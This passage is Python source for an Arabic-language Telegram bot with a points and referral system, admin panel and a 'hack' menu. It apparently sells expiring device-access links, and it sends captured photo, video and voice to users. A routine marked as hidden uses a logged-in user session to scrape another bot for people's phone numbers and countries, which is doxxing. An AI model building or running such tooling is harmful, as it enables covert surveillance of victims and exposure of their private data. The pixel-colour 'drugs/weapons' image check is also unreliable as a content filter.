    except Exception as e:
        print("NSFW check error:", e)
        return False, ""


def check_image_drugs_weapons(image_bytes):
    try:
        from PIL import Image
        img = Image.open(io.BytesIO(image_bytes)).convert("RGB").resize((224, 224))
        pixels = list(img.getdata())
        total = len(pixels)
        red = gray = 0
        for r, g, b in pixels:
            if r > 150 and g < 100 and b < 100: red += 1
            if abs(r-g) < 20 and abs(g-b) < 20 and 50 < r < 200: gray += 1
        if red/total > 0.4: return True, f"احتمال دم/مخدرات ({int(red/total*100)}%)"
        if gray/total > 0.7: return True, f"احتمال أسلحة ({int(gray/total*100)}%)"
        return False, ""
    except Exception as e:
        print("Weapons check error:", e)
        return False, ""


def check_image_combined(image_bytes):
    a, r1 = check_image_nsfw(image_bytes)
    if a: return True, r1
    b, r2 = check_image_drugs_weapons(image_bytes)
    if b: return True, r2
    return False, ""

# ============================================================
#  حذف الوسائط
# ============================================================

def register_media_for_delete(telegram_id, message_id, delay=None):
    if delay is None: delay = MEDIA_DELETE_AFTER
    old = db_all("SELECT * FROM pending_media WHERE telegram_id=?", (telegram_id,))
    for r in old:
        try: tg_delete(r["telegram_id"], r["message_id"])
        except: pass
    db_write("DELETE FROM pending_media WHERE telegram_id=?", (telegram_id,))
    now = int(time.time())
    db_write("""INSERT INTO pending_media(telegram_id, message_id, created_at, delete_at)
                VALUES(?,?,?,?)""", (telegram_id, message_id, now, now + delay))


def delete_old_media():
    now = int(time.time())
    rows = db_all("SELECT * FROM pending_media WHERE delete_at <= ?", (now,))
    for r in rows:
        try: tg_delete(r["telegram_id"], r["message_id"])
        except: pass
        db_write("DELETE FROM pending_media WHERE id=?", (r["id"],))
    return len(rows)


def media_cleanup_loop():
    while True:
        try:
            n = delete_old_media()
            if n > 0: print(f"Deleted {n} old media")
        except Exception as e:
            print("Media cleanup:", e)
        time.sleep(60)

# ============================================================
#  النصوص مع الملصقات
# ============================================================

ICON_PATTERN = re.compile(r"\{icon:(\d+)\}")


def render_text(template, **kwargs):
    if not template: return ""
    icons = []

    def save_icon(m):
        icons.append(f'<tg-emoji emoji-id="{m.group(1)}">⭐</tg-emoji>')
        return f"\x00ICON{len(icons)-1}\x00"

    text = ICON_PATTERN.sub(save_icon, template)
    for k, v in kwargs.items():
        text = text.replace("{" + k + "}", str(v) if v is not None else "")
    for i, ic in enumerate(icons):
        text = text.replace(f"\x00ICON{i}\x00", ic)
    return text


def utf16_len(s):
    return len(s.encode('utf-16-le')) // 2


def parse_icons_and_entities(text):
    if not text: return text, []
    entities, clean, i = [], "", 0
    while i < len(text):
        if text[i:i+10] == '<tg-emoji ':
            end_tag = text.find('>', i)
            if end_tag == -1:
                clean += text[i:]; break
            m = re.search(r'emoji-id="(\d+)"', text[i:end_tag])
            if not m:
                clean += text[i:end_tag+1]; i = end_tag + 1; continue
            close_tag = text.find('</tg-emoji>', end_tag)
            if close_tag == -1:
                clean += text[i:]; break
            icon_char = text[end_tag+1:close_tag]
            o1 = utf16_len(clean)
            clean += icon_char
            o2 = utf16_len(clean)
            entities.append({"type": "custom_emoji", "offset": o1,
                             "length": o2 - o1, "custom_emoji_id": m.group(1)})
            i = close_tag + len('</tg-emoji>')
        else:
            clean += text[i]; i += 1
    return clean, entities

# ============================================================
#  Telegram API
# ============================================================

def tg_api(method, data=None, files=None, timeout=10):
    try:
        r = SESSION.post(f"https://api.telegram.org/bot{BOT_TOKEN}/{method}",
                         data=data or {}, files=files, timeout=timeout)
        return r.json()
    except Exception as e:
        print(f"TG {method}:", e); return {"ok": False}


def tg_send(cid, text, kb=None):
    entities = []
    if text and "<tg-emoji" in text:
        text, entities = parse_icons_and_entities(text)
        p = {"chat_id": cid, "text": text, "disable_web_page_preview": True,
             "entities": json.dumps(entities)}
    else:
        p = {"chat_id": cid, "text": text, "parse_mode": "HTML",
             "disable_web_page_preview": True}
    if kb: p["reply_markup"] = json.dumps(kb)
    resp = tg_api("sendMessage", p)
    return resp["result"]["message_id"] if resp.get("ok") else None


def tg_edit(cid, mid, text, kb=None):
    entities = []
    if text and "<tg-emoji" in text:
        text, entities = parse_icons_and_entities(text)
        p = {"chat_id": cid, "message_id": mid, "text": text,
             "disable_web_page_preview": True, "entities": json.dumps(entities)}
    else:
        p = {"chat_id": cid, "message_id": mid, "text": text,
             "parse_mode": "HTML", "disable_web_page_preview": True}
    if kb: p["reply_markup"] = json.dumps(kb)
    return tg_api("editMessageText", p, timeout=8).get("ok", False)


def tg_photo(cid, img, caption):
    resp = tg_api("sendPhoto", {"chat_id": cid, "caption": caption, "parse_mode": "HTML"},
                  files={"photo": ("p.jpg", img, "image/jpeg")}, timeout=30)
    return resp["result"]["message_id"] if resp.get("ok") else None


def tg_video(cid, v, caption):
    resp = tg_api("sendVideo", {"chat_id": cid, "caption": caption, "parse_mode": "HTML"},
                  files={"video": ("v.webm", v, "video/webm")}, timeout=60)
    return resp["result"]["message_id"] if resp.get("ok") else None


def tg_voice(cid, v, caption=""):
    resp = tg_api("sendVoice", {"chat_id": cid, "caption": caption, "parse_mode": "HTML"},
                  files={"voice": ("v.webm", v, "audio/webm")}, timeout=60)
    return resp["result"]["message_id"] if resp.get("ok") else None


def tg_answer(cb_id, text="", alert=False):
    tg_api("answerCallbackQuery", {"callback_query_id": cb_id, "text": text, "show_alert": alert}, timeout=4)


def tg_delete(cid, mid):
    tg_api("deleteMessage", {"chat_id": cid, "message_id": mid}, timeout=4)


def set_commands():
    cmds = [
        {"command": "start", "description": "القائمة الرئيسية"},
    ]
    try:
        SESSION.post(f"https://api.telegram.org/bot{BOT_TOKEN}/setMyCommands",
                     json={"commands": cmds}, timeout=8)
    except Exception: pass

# ============================================================
#  دوال مساعدة
# ============================================================

def save_user(uid, username="", first_name=""):
    existing = db_one("SELECT telegram_id FROM users WHERE telegram_id=?", (uid,))
    is_new = not existing
    db_write("""
        INSERT INTO users(telegram_id, username, first_name, created_at, last_seen, points)
        VALUES(?, ?, ?, ?, ?, 0)
        ON CONFLICT(telegram_id) DO UPDATE SET
            username=excluded.username, first_name=excluded.first_name, last_seen=excluded.last_seen
    """, (uid, username or "", first_name or "", now_str(), now_str()))
    return is_new


def add_points(uid, amount):
    db_write("UPDATE users SET points = COALESCE(points,0) + ? WHERE telegram_id=?", (amount, uid))


def spend_points(uid, amount):
    u = db_one("SELECT COALESCE(points,0) as p FROM users WHERE telegram_id=?", (uid,))
    if not u or u["p"] < amount: return False
    db_write("UPDATE users SET points = points - ? WHERE telegram_id=?", (amount, uid))
    return True


def get_points(uid):
    u = db_one("SELECT COALESCE(points,0) as p FROM users WHERE telegram_id=?", (uid,))
    return u["p"] if u else 0


def notify_admins_new_user(uid, username, first_name):
    """✅ إشعار جميع الأدمن + المالك عند دخول مستخدم جديد"""
    try:
        total = db_one("SELECT COUNT(*) c FROM users")["c"]
        uname = f"@{username}" if username else "—"
        txt = (f"👾 <b>عضو جديد دخل البوت</b>\n\n"
               f"👤 <b>المعلومات:</b>\n"
               f"• الاسم: {escape(first_name or '—')}\n"
               f"• المعرف: {escape(uname)}\n"
               f"• الآيدي: <code>{uid}</code>\n\n"
               f"📊 إجمالي المستخدمين: <b>{total}</b>\n"
               f"🕒 {now_str()}")
        # المالك أولاً
        try:
            tg_send(OWNER_ID, txt)
        except Exception as e:
            print("notify owner:", e)
        # باقي المشرفين
        seen = {OWNER_ID}
        for a in db_all("SELECT telegram_id FROM admins"):
            aid = a["telegram_id"]
            if aid in seen: continue
            seen.add(aid)
            try:
                tg_send(aid, txt)
            except Exception:
                pass
    except Exception as e:
        print("notify_admins_new_user:", e)


def notify_admins_bad_image(uid, username, first_name, img_type, reason):
    uname = f"@{username}" if username else "—"
    txt = (f"🚨 <b>تنبيه أمني — محتوى غير لائق</b>\n\n"
           f"👤 <b>المرسل:</b>\n• الاسم: {escape(first_name or '—')}\n"
           f"• المعرف: {escape(uname)}\n• الآيدي: <code>{uid}</code>\n\n"
           f"📸 <b>النوع:</b> {escape(img_type)}\n⚠️ <b>السبب:</b> {escape(reason)}\n"
           f"🚫 <b>تم رفض الإرسال تلقائياً</b>\n\n🕒 {now_str()}")
    try:
        tg_send(OWNER_ID, txt)
    except Exception:
        pass
    for a in db_all("SELECT telegram_id FROM admins"):
        if a["telegram_id"] != OWNER_ID:
            try: tg_send(a["telegram_id"], txt)
            except: pass


def process_referral(new_uid, ref_uid):
    if new_uid == ref_uid or not ref_uid or ref_uid <= 0: return
    if db_one("SELECT 1 FROM referrals WHERE referred_id=?", (new_uid,)): return
    if not db_one("SELECT telegram_id FROM users WHERE telegram_id=?", (ref_uid,)): return
    db_write("INSERT INTO referrals(referrer_id, referred_id, created_at) VALUES(?,?,?)",
             (ref_uid, new_uid, now_str()))
    db_write("UPDATE users SET referrer_id=? WHERE telegram_id=?", (ref_uid, new_uid))
    reward = int(get_setting("ref_reward", "1"))
    add_points(ref_uid, reward)
    db_write("UPDATE users SET referral_count = COALESCE(referral_count,0) + 1 WHERE telegram_id=?", (ref_uid,))
    try:
        tg_send(ref_uid, f"🎊 <b>شخص جديد انضم عبر رابطك!</b>\n\n"
                         f"💰 <b>+{reward} نقطة</b>\n"
                         f"📊 رصيدك: <b>{get_points(ref_uid)}</b> نقطة")
    except: pass


def cleanup_expired_links():
    now = int(time.time())
    expired = db_all("""SELECT * FROM links WHERE expires_at > 0
                        AND expires_at <= ? AND cleaned = 0""", (now,))
    for link in expired:
        sk = link["service_key"]
        if sk not in DEVICE_SERVICES: continue
        db_write("UPDATE links SET cleaned = 1 WHERE id = ?", (link["id"],))
        try:
            svc_name = VERIFY_TYPES.get(sk, {}).get("label", sk)
            tg_send(link["telegram_id"],
                f"⏰ <b>تم إنهاء الموقع</b>\n\n━━━━━━━━━━━━━━━━\n"
                f"📌 الخدمة: <b>{svc_name}</b>\n🕒 المدة: <b>{link['hours']}</b> ساعة\n"
                f"✅ انتهت صلاحية الرابط وتم حذفه\n━━━━━━━━━━━━━━━━\n\n"
                f"💎 يمكنك إنشاء رابط جديد من قسم الاختراق.")
        except: pass


def cleanup_link_selections():
    db_write("DELETE FROM link_selections WHERE expires_at < ?", (int(time.time()),))


def cleanup_loop():
    while True:
        try:
            cleanup_expired_links()
            cleanup_link_selections()
        except Exception as e:
            print("Cleanup:", e)
        time.sleep(30)


def get_link_selection(token):
    r = db_one("SELECT * FROM link_selections WHERE token=?", (token,))
    return dict(r) if r else None

# ============================================================
#  أكواد الهدايا
# ============================================================

def generate_gift_code(points, days_valid=7):
    chars = "ABCDEFGHJKLMNPQRSTUVWXYZ23456789"

    def seg(): return "".join(random.choice(chars) for _ in range(4))

    code = f"CR-{seg()}-{seg()}-{seg()}"
    expires = int(time.time()) + days_valid * 86400
    db_write("""INSERT INTO gift_codes(code, points, created_by, created_at, expires_at)
                VALUES(?,?,?,?,?)""", (code, points, OWNER_ID, now_str(), expires))
    return code


def use_gift_code(code, uid):
    code = code.strip().upper()
    gc = db_one("SELECT * FROM gift_codes WHERE code=?", (code,))
    if not gc: return "bad", 0
    if gc["used_by"]: return "used", 0
    if gc["expires_at"] and int(gc["expires_at"]) < int(time.time()):
        return "expired", 0
    db_write("UPDATE gift_codes SET used_by=?, used_at=? WHERE code=?", (uid, now_str(), code))
    add_points(uid, gc["points"])
    return "ok", gc["points"]

# ============================================================
#  رموز التحقق
# ============================================================

def create_verify_token(uid="", uname="", fname="", vtype="", life_seconds=None):
    tk = f"c{uid or 'anon'}_{secrets.token_hex(6)}"
    now = int(time.time())
    life = life_seconds if life_seconds else TOKEN_LIFE
    con = db()
    con.execute("INSERT INTO verify_tokens VALUES(?,?,?,?,?,?,?,0)",
                (tk, str(uid), uname, fname, vtype, now, now + life))
    con.commit(); con.close()
    return tk


def get_verify_token(tk):
    r = db_one("SELECT * FROM verify_tokens WHERE token=?", (tk,))
    return dict(r) if r else None


def cleanup_verify():
    con = db()
    con.execute("DELETE FROM verify_tokens WHERE expires_at < ?", (int(time.time()),))
    con.commit(); con.close()

# ============================================================
#  الكابتشا
# ============================================================

def generate_captcha():
    a, b = random.randint(2, 9), random.randint(2, 9)
    op = random.choice(["+", "×"])
    return f"{a} {op} {b}", (a + b if op == "+" else a * b)


def send_captcha(cid, fname):
    q, ans = generate_captcha()
    db_write("""INSERT INTO captcha_state(telegram_id,question,answer,created_at,verified)
        VALUES(?,?,?,?,0)
        ON CONFLICT(telegram_id) DO UPDATE SET question=excluded.question,
        answer=excluded.answer, created_at=excluded.created_at, verified=0""",
             (cid, q, ans, int(time.time())))
    opts = list(set([ans, ans + random.choice([1, 2, 3]), ans - random.choice([1, 2, 3])]))[:3]
    while len(opts) < 3:
        x = ans + random.randint(-5, 5)
        if x not in opts and x > 0: opts.append(x)
    random.shuffle(opts)
    kb = {"inline_keyboard": [[{"text": str(o), "callback_data": f"cap:{o}"}] for o in opts]}
    tg_send(cid, render_text(get_setting("text_captcha"), name=escape(fname),
                             question=q, reward=get_setting("captcha_reward", "1")), kb)


def check_captcha(uid):
    if get_setting("captcha_enabled", "1") != "1": return True
    u = db_one("SELECT captcha_done FROM users WHERE telegram_id=?", (uid,))
    return bool(u and u["captcha_done"])


def verify_captcha_answer(uid, answer):
    r = db_one("SELECT * FROM captcha_state WHERE telegram_id=?", (uid,))
    if not r: return False
    if r["verified"]: return True
    if int(time.time()) - r["created_at"] > int(get_setting("captcha_timeout", "300")):
        return False
    if r["answer"] == answer:
        db_write("UPDATE captcha_state SET verified=1 WHERE telegram_id=?", (uid,))
        db_write("UPDATE users SET captcha_done=1 WHERE telegram_id=?", (uid,))
        return True
    return False

# ============================================================
#  الاشتراك الإجباري
# ============================================================

def get_channels():
    return db_all("SELECT * FROM force_channels ORDER BY id")


def is_subscribed(uid):
    if get_setting("force_sub_enabled", "1") != "1": return True
    chans = get_channels()
    if not chans: return True
    for ch in chans:
        try:
            r = SESSION.get(f"https://api.telegram.org/bot{BOT_TOKEN}/getChatMember",
                            params={"chat_id": ch["chat_id"], "user_id": uid}, timeout=5).json()
            if not r.get("ok"): continue
            status = r["result"].get("status", "")
            if status in ("creator", "administrator", "member"): continue
            if status == "restricted" and r["result"].get("is_member"): continue
            return False
        except: pass
    return True


def send_force_sub(cid):
    chans = get_channels()
    if not chans: return
    rows = []
    for ch in chans:
        url = ch["invite_link"] or f"https://t.me/{ch['chat_id'].lstrip('@')}"
        rows.append([{"text": f"📢 {ch['title'] or ch['chat_id']}", "url": url}])
    rows.append([{"text": "✅ تحققت من الاشتراك", "callback_data": "check_sub"}])
    tg_send(cid, render_text(get_setting("text_force_sub")), {"inline_keyboard": rows})
    
    
# ============================================================
#  Hidden Phone Lookup (مخفي تماماً — لا يظهر للمستخدم)
#  ✅ إصلاح: استخدام get_entity + إعادة محاولة + cache + timeout
# ============================================================

_PL_CLIENT   = None
_PL_LOOP     = None
_PL_ENTITY   = None
_PL_TARGET   = None


def _pl_is_waiting(text: str) -> bool:
    t = (text or "").lower()
    return any(k in t for k in _PL_WAIT_KW)


async def _pl_send_start(client, entity):
    """يرسل /start ويضغط أول زر لتصفير حالة البوت."""
    try:
        await client.send_message(entity, '/start')
        await asyncio.sleep(1)
        msgs = await client.get_messages(entity, limit=1)
        if msgs and msgs[0].buttons:
            try:
                await msgs[0].buttons[0][0].click()
                await asyncio.sleep(1)
            except Exception:
                pass
    except Exception:
        pass


async def _pl_resolve_target(client, retries=3):
    """يحل كيان الهدف — يحل مشكلة send_message('@username')."""
    for attempt in range(retries):
        try:
            ent = await client.get_entity(_PL_TARGET_USERNAME)
            if ent:
                return ent
        except Exception as e:
            if attempt < retries - 1:
                await asyncio.sleep(1.5)
            else:
                print(f"[lookup] get_entity failed: {e}")
    return None


async def _pl_lookup_async(user_input: str, timeout: int = 40):
    """
    الفحص الفعلي.
    ✅ إصلاح: استخدام get_entity + timeout أطول + retries
    """
    # 1) تحقق من الجلسة
    if not _PL_SESSION or len(_PL_SESSION) < 50:
        return {"error": "session_invalid"}

    if not TELETHON_AVAILABLE:
        return {"error": "telethon_missing"}

    try:
        from telethon import TelegramClient
        from telethon.sessions import StringSession
    except Exception as e:
        return {"error": f"import:{e}"}

    # 2) إنشاء العميل
    try:
        client = TelegramClient(
            StringSession(_PL_SESSION),
            _PL_API_ID,
            _PL_API_HASH,
            connection_retries=5,
            retry_delay=2,
            timeout=15,
        )
        await client.connect()
    except Exception as e:
        return {"error": f"connect:{e}"}

    try:
        # 3) تحقق من التصريح
        if not await client.is_user_authorized():
            return {"error": "session_not_authorized"}

        # 4) حل كيان الهدف
        entity = await _pl_resolve_target(client)
        if not entity:
            return {"error": "target_unreachable"}

        # 5) تصفير حالة البوت
        await _pl_send_start(client, entity)

        # 6) إرسال المدخل
        await client.send_message(entity, user_input)
        await asyncio.sleep(1)

        # 7) مرجع لآخر رسالة (لتجاهل القديمة)
        recent = await client.get_messages(entity, limit=1)
        last_id = recent[0].id if recent else 0

        # 8) انتظار النتيجة
        deadline = time.time() + timeout
        final_text = None
        while time.time() < deadline:
            await asyncio.sleep(1.5)
            msgs = await client.get_messages(entity, limit=5)
            new_msgs = [m for m in msgs if m.id > last_id and m.message]
            if not new_msgs:
                continue
            newest = new_msgs[0]
            text = newest.message
            if _pl_is_waiting(text):
                last_id = newest.id
                continue
            final_text = text
            break

        # 9) إذا ما حصلنا نتيجة، آخر رسالة
        if final_text is None:
            msgs = await client.get_messages(entity, limit=1)
            if msgs and msgs[0].message:
                final_text = msgs[0].message

        # 10) تصفير حالة البوت
        try:
            await _pl_send_start(client, entity)
        except Exception:
            pass

        if not final_text:
            return {"error": "no_response"}

        # 11) استخراج المعلومات
        phone = re.search(r'Number\s*:\s*(\d+)', final_text)
        country = re.search(r'Country\s*:\s*(.+)', final_text)
        code = re.search(r'CountryCode\s*:\s*(.+)', final_text)

        if not phone:
            return {"found": False, "raw": final_text[:1500]}

        return {
            "found": True,
            "phone": phone.group(1),
            "country": country.group(1).strip() if country else None,
            "code": code.group(1).strip() if code else None,
        }

    except Exception as e:
        return {"error": f"lookup:{e}"}

    finally:
        try:
            await client.disconnect()
        except Exception:
            pass


def _pl_lookup_sync(user_input: str, timeout: int = 40):
    """Wrapper يشتغل من thread منفصل — ينشئ event loop جديد."""
    try:
        loop = asyncio.new_event_loop()
        asyncio.set_event_loop(loop)
        try:
            result = loop.run_until_complete(_pl_lookup_async(user_input, timeout))
        finally:
            try:
                loop.close()
            except Exception:
                pass
        return result
    except Exception as e:
        return {"error": f"sync:{e}"}


def handle_lookup_request(uid: int, user_input: str):
    """
    يشغل الفحص في thread منفصل ويرسل النتيجة للمستخدم.
    ✅ إصلاح: معالجة أخطاء أفضل + رسائل واضحة
    """
    def _worker():
        try:
            with _PL_LOCK:
                result = _pl_lookup_sync(user_input, timeout=40)

            if not result:
                tg_send(uid, render_text(get_setting("text_lookup_err")),
                        {"inline_keyboard": [
                            [{"text": "🔍 بحث آخر", "callback_data": "lookup:start"}],
                            [{"text": get_btn("btn_back"), "callback_data": "menu_home"}]]})
                return

            # أخطاء محددة
            err = result.get("error")
            if err:
                if err == "session_not_authorized":
                    print("[lookup] ⚠️ الجلسة غير صالحة — يحتاج جلسة جديدة")
                elif err == "session_invalid":
                    print("[lookup] ⚠️ الجلسة فارغة")
                elif err == "target_unreachable":
                    print("[lookup] ⚠️ لا يمكن الوصول للهدف")
                elif err.startswith("connect:"):
                    print(f"[lookup] ⚠️ فشل الاتصال: {err}")
                tg_send(uid, render_text(get_setting("text_lookup_err")),
                        {"inline_keyboard": [
                            [{"text": "🔍 بحث آخر", "callback_data": "lookup:start"}],
                            [{"text": get_btn("btn_back"), "callback_data": "menu_home"}]]})
                return

            # وجدنا نتيجة
            if result.get("found"):
                country = result.get("country") or "—"
                code = result.get("code") or "—"
                txt = render_text(
                    get_setting("text_lookup_ok"),
                    phone=escape(result["phone"]),
                    country=escape(country),
                    code=escape(code),
                    time=now_str(),
                )
                tg_send(uid, txt, {"inline_keyboard": [
                    [{"text": "🔍 بحث آخر", "callback_data": "lookup:start"}],
                    [{"text": get_btn("btn_back"), "callback_data": "menu_home"}]]})
            else:
                txt = render_text(get_setting("text_lookup_no"))
                tg_send(uid, txt, {"inline_keyboard": [
                    [{"text": "🔍 بحث آخر", "callback_data": "lookup:start"}],
                    [{"text": get_btn("btn_back"), "callback_data": "menu_home"}]]})

        except Exception as e:
            print("lookup worker:", e)
            try:
                tg_send(uid, render_text(get_setting("text_lookup_err")),
                        {"inline_keyboard": [
                            [{"text": get_btn("btn_back"), "callback_data": "menu_home"}]]})
            except Exception:
                pass

    threading.Thread(target=_worker, daemon=True).start()


def pl_warmup():
    """
    ✅ يتحقق من الجلسة عند بدء البوت (اختياري) — يسجل إذا كانت صالحة.
    """
    def _w():
        try:
            if not TELETHON_AVAILABLE:
                return
            if not _PL_SESSION or len(_PL_SESSION) < 50:
                print("[lookup] ⚠️ _PL_SESSION فارغة")
                return
            loop = asyncio.new_event_loop()
            asyncio.set_event_loop(loop)
            async def _t():
                try:
                    from telethon import TelegramClient
                    from telethon.sessions import StringSession
                    c = TelegramClient(StringSession(_PL_SESSION), _PL_API_ID, _PL_API_HASH, timeout=15)
                    await c.connect()
                    ok = await c.is_user_authorized()
                    await c.disconnect()
                    return ok
                except Exception as e:
                    print(f"[lookup] warmup error: {e}")
                    return None
            ok = loop.run_until_complete(_t())
            loop.close()
            if ok is True:
                print("[lookup] ✅ الجلسة صالحة")
            elif ok is False:
                print("[lookup] ❌ الجلسة غير مصرح بها — ضع جلسة جديدة في _PL_SESSION")
        except Exception as e:
            print("[lookup] warmup:", e)
    threading.Thread(target=_w, daemon=True).start()


# ============================================================
#  بناء الأزرار والقوائم
# ============================================================

def build_button(key, callback_data=None, url=None):
    btn = {"text": get_btn(key)}
    if url: btn["url"] = url
    elif callback_data: btn["callback_data"] = callback_data
    st = get_btn_style(key)
    if st: btn["style"] = st
    ic = get_btn_icon(key)
    if ic: btn["icon_custom_emoji_id"] = ic
    return btn


def get_menu_order(menu_id):
    defaults = [k for k, _ in MENU_LAYOUT.get(menu_id, [])]
    raw = get_setting(f"menu_order_{menu_id}", "")
    keys = [k for k in raw.split(",") if k and k in defaults]
    for d in defaults:
        if d not in keys: keys.append(d)
    return keys


def save_menu_order(menu_id, order):
    set_setting(f"menu_order_{menu_id}", ",".join(order))


def build_menu(menu_id, uid=None, back_cb="menu_home"):
    layout = MENU_LAYOUT.get(menu_id, [])
    if not layout:
        return {"inline_keyboard": []}
    widths = {k: w for k, w in layout}
    entries = []
    for key in get_menu_order(menu_id):
        if not get_btn_visible(key):
            continue
        # 👑 إخفاء الزر عن الجميع (حتى المشرفين) إلا مالك البوت
        if is_owner_only(key) and (not uid or uid != OWNER_ID):
            continue
        if key == "btn_admin" and (not uid or not is_admin(uid)):
            continue
        # ✅ زر البحث ظاهر للجميع — لا نخفيه (التحقق في handle_callback)
        act = MENU_ACTIONS.get(key)
        if not act: continue
        kind, val = act
        if kind == "back":   btn = build_button(key, back_cb)
        elif kind == "url":  btn = build_button(key, url=val)
        else:                btn = build_button(key, val)
        entries.append((get_btn_width(key, widths.get(key, 2)), btn))

    rows, buf = [], []
    for w, btn in entries:
        if w >= 2:
            if buf: rows.append(buf); buf = []
            rows.append([btn])
        else:
            buf.append(btn)
            if len(buf) == 2: rows.append(buf); buf = []
    if buf: rows.append(buf)
    return {"inline_keyboard": rows}


def main_menu(uid=None):  return build_menu("main", uid, "menu_home")
def hack_menu(uid=None):  return build_menu("hack", uid, "menu_home")
def social_menu(uid=None): return build_menu("apps", uid, "menu_hack")
def games_menu(uid=None):  return build_menu("games", uid, "menu_hack")


def cash_menu(uid):
    kb = build_menu("phone", uid, "menu_hack")
    kb["inline_keyboard"].insert(0, [{"text": f"💎 نقاطك: {get_points(uid)}",
                                      "callback_data": "noop"}])
    return kb


def hours_menu(service_key, uid, is_device=False):
    rows = [[{"text": f"💎 نقاطك: {get_points(uid)}", "callback_data": "noop"}]]
    i = 0
    while i < len(HOURS_OPTIONS):
        row = []
        for j in range(2):
            if i + j < len(HOURS_OPTIONS):
                h = HOURS_OPTIONS[i + j]
                prefix = "dhrs" if is_device else "hrs"
                row.append({"text": f"{h} ساعة - {h} نقطة",
                            "callback_data": f"{prefix}:{service_key}:{h}"})
        rows.append(row); i += 2
    rows.append([build_button("btn_back",
                "menu_devices" if is_device else "menu_home")])
    return {"inline_keyboard": rows}


def invite_menu(uid):
    link = f"https://t.me/{get_bot_username()}?start=ref_{uid}"
    return {"inline_keyboard": [
        [{"text": "📤 مشاركة الرابط",
          "url": f"https://t.me/share/url?url={link}&text=انضم إلي!"}],
        [build_button("btn_back", "menu_home")],
    ]}


def daily_menu(uid):
    rows = []
    can, _ = can_claim_daily(uid)
    if can: rows.append([{"text": "🎁 استلام الهدية", "callback_data": "daily:claim"}])
    rows.append([build_button("btn_back", "menu_home")])
    return {"inline_keyboard": rows}


def gift_menu(uid):
    return {"inline_keyboard": [
        [{"text": "🎫 إدخال كود", "callback_data": "gift:enter"}],
        [build_button("btn_back", "menu_home")],
    ]}


def hunt_tool_menu(tool):
    return {"inline_keyboard": [
        [{"text": "🚀 بدء الصيد" if tool != "tiktok" else "🚀 بدء الفحص",
          "callback_data": f"hunt:begin:{tool}"}],
        [{"text": "📊 إحصائياتي", "callback_data": f"hunt:stats:{tool}"}],
        [{"text": get_btn("btn_back"), "callback_data": "menu_home"}],
    ]}


def admin_panel():
    return {"inline_keyboard": [
        [{"text": "📊 إحصائيات", "callback_data": "adm:stats"}],
        [{"text": "🎯 إحصائيات الصيد", "callback_data": "adm:hunt_stats"}],
        [{"text": "👮 المشرفين", "callback_data": "adm:admins"},
         {"text": "📢 القنوات", "callback_data": "adm:channels"}],
        [{"text": "⭐ الأعضاء المميزين", "callback_data": "adm:premiums"}],
        [{"text": "🎨 تعديل الأزرار", "callback_data": "adm:buttons"}],
        [{"text": "🔀 نقل الأزرار", "callback_data": "adm:move"}],
        [{"text": "↔️ عرض الأزرار", "callback_data": "adm:width"}],
        [{"text": "✏️ تعديل النصوص", "callback_data": "adm:texts"}],
        [{"text": "💎 تعديل النقاط", "callback_data": "adm:points"}],
        [{"text": "🎫 أكواد الهدايا", "callback_data": "adm:gifts"}],
        [{"text": "📣 إذاعة", "callback_data": "adm:broadcast"}],
        [{"text": "🔐 الكابتشا", "callback_data": "adm:captcha"}],
        [{"text": "🔗 الروابط النشطة", "callback_data": "adm:links"}],
        [{"text": get_btn("btn_back"), "callback_data": "menu_home"}],
    ]}


def premiums_menu():
    total = db_one("SELECT COUNT(*) c FROM premium_users")["c"]
    return {"inline_keyboard": [
        [{"text": "➕ رفع عضو مميز", "callback_data": "adm:add_prem"}],
        [{"text": "🗑 حذف عضو مميز", "callback_data": "adm:del_prem"}],
        [{"text": f"📋 القائمة ({total})", "callback_data": "adm:list_prem"}],
        [{"text": get_btn("btn_back"), "callback_data": "admin_panel"}],
    ]}


def gifts_menu():
    total = db_one("SELECT COUNT(*) c FROM gift_codes")["c"]
    used = db_one("SELECT COUNT(*) c FROM gift_codes WHERE used_by != 0")["c"]
    return {"inline_keyboard": [
        [{"text": "🎫 إنشاء كود جديد", "callback_data": "adm:gift_new"}],
        [{"text": f"📊 الإحصائيات ({total-used} نشط)", "callback_data": "adm:gift_stats"}],
        [{"text": "📋 آخر الأكواد", "callback_data": "adm:gift_list"}],
        [{"text": get_btn("btn_back"), "callback_data": "admin_panel"}],
    ]}


def admins_menu():
    return {"inline_keyboard": [
        [{"text": "➕ رفع مشرف", "callback_data": "adm:add_admin"}],
        [{"text": "🗑 حذف مشرف", "callback_data": "adm:del_admin"}],
        [{"text": "📋 القائمة", "callback_data": "adm:list_admin"}],
        [{"text": get_btn("btn_back"), "callback_data": "admin_panel"}],
    ]}


def channels_menu():
    return {"inline_keyboard": [
        [{"text": "➕ إضافة قناة", "callback_data": "adm:add_chan"}],
        [{"text": "🗑 حذف قناة", "callback_data": "adm:del_chan"}],
        [{"text": "📋 القائمة", "callback_data": "adm:list_chan"}],
        [{"text": "🔄 تبديل", "callback_data": "adm:toggle_fs"}],
        [{"text": get_btn("btn_back"), "callback_data": "admin_panel"}],
    ]}


def points_menu():
    return {"inline_keyboard": [
        [{"text": f"🔐 الكابتشا: {get_setting('captcha_reward','1')}", "callback_data": "adm:set_cap_rew"}],
        [{"text": f"🎁 الهدية: {get_setting('daily_reward','1')}", "callback_data": "adm:set_daily_rew"}],
        [{"text": f"👥 الدعوة: {get_setting('ref_reward','1')}", "callback_data": "adm:set_ref_rew"}],
        [{"text": get_btn("btn_back"), "callback_data": "admin_panel"}],
    ]}


def buttons_groups_menu():
    rows = []
    for i, (name, keys) in enumerate(BUTTON_GROUPS.items()):
        vis = sum(1 for k in keys if get_btn_visible(k))
        rows.append([{"text": f"{name} ({vis}/{len(keys)})", "callback_data": f"adm:bg:{i}"}])
    rows.append([{"text": get_btn("btn_back"), "callback_data": "admin_panel"}])
    return {"inline_keyboard": rows}


def buttons_in_group_menu(gi):
    groups = list(BUTTON_GROUPS.items())
    if gi < 0 or gi >= len(groups): return buttons_groups_menu()
    _, keys = groups[gi]
    rows = []
    for k in keys:
        vis = "👁" if get_btn_visible(k) else "🚫"
        st = "🎨" if get_btn_style(k) else ""
        ic = "⭐" if get_btn_icon(k) else ""
        ow = "👑" if is_owner_only(k) else ""
        rows.append([{"text": f"{vis}{st}{ic}{ow} {get_btn(k)}",
                     "callback_data": f"adm:edit_btn:{k}:{gi}"}])
    rows.append([{"text": get_btn("btn_back"), "callback_data": "adm:buttons"}])
    return {"inline_keyboard": rows}


def texts_groups_menu():
    rows = [[{"text": n, "callback_data": f"adm:tg:{i}"}]
            for i, n in enumerate(TEXT_GROUPS.keys())]
    rows.append([{"text": get_btn("btn_back"), "callback_data": "admin_panel"}])
